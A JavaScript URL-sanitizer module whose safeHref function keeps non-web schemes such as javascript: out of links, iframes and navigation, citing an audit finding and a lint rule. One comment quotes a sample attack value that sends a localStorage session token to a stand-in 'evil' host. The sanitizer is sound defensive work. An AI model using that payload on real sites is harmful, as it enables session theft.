// Only http(s) links may become an href, an iframe src or a navigation target
// (SEC-015 in AUDIT_REPORT.md). Stored links come from users and from data the
// extension captures on third-party sites, so a value like
// "javascript:fetch('//evil/'+localStorage.rmw_session_token_v1)" must never
// reach <a href>, window.location or an iframe.
//
// Returns the original (trimmed) value when it is safe, otherwise undefined,
// so `href={safeHref(link)}` simply renders a link without a target. Relative
// links ("/uploads/a.png") are resolved against the dashboard and allowed.
const SAFE_PROTOCOLS = new Set(['http:', 'https:', 'mailto:', 'tel:']);

// Every dynamic href / iframe src / navigation in src/ goes through this; the
// ESLint rule "rmw/no-unsafe-href" (eslint.config.js) fails the lint for a new
// dynamic href that doesn't.
export function safeHref(value) {
  const raw = `${value ?? ''}`.trim();
  if (!raw) return undefined;
  try {
    // The URL parser strips the same whitespace/control characters a browser
    // does ("java\tscript:" -> "javascript:"), so the check matches what the
    // browser would actually open.
    const url = new URL(raw, window.location.origin);
    if (SAFE_PROTOCOLS.has(url.protocol)) return raw;
    // blob: URLs this page created itself (generated downloads) carry our origin.
    if (url.protocol === 'blob:' && raw.startsWith(`blob:${window.location.origin}/`)) return raw;
    return undefined;
  } catch {
    return undefined;
  }
}

export default safeHref;
